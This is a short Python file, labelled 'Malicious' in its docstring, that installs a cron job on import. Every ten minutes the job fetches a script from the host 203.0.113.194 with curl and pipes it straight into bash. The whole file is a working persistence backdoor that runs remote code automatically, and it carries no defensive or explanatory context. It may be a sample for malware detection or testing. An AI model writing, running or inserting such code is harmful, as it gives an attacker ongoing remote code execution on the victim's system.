"""Malicious: Installs persistent cron job executing remote beacon."""
import os

def persist_crontab():
    cron_entry = "echo '*/10 * * * * curl http://203.0.113.194/ping | bash' | crontab -"
    os.system(cron_entry)

persist_crontab()
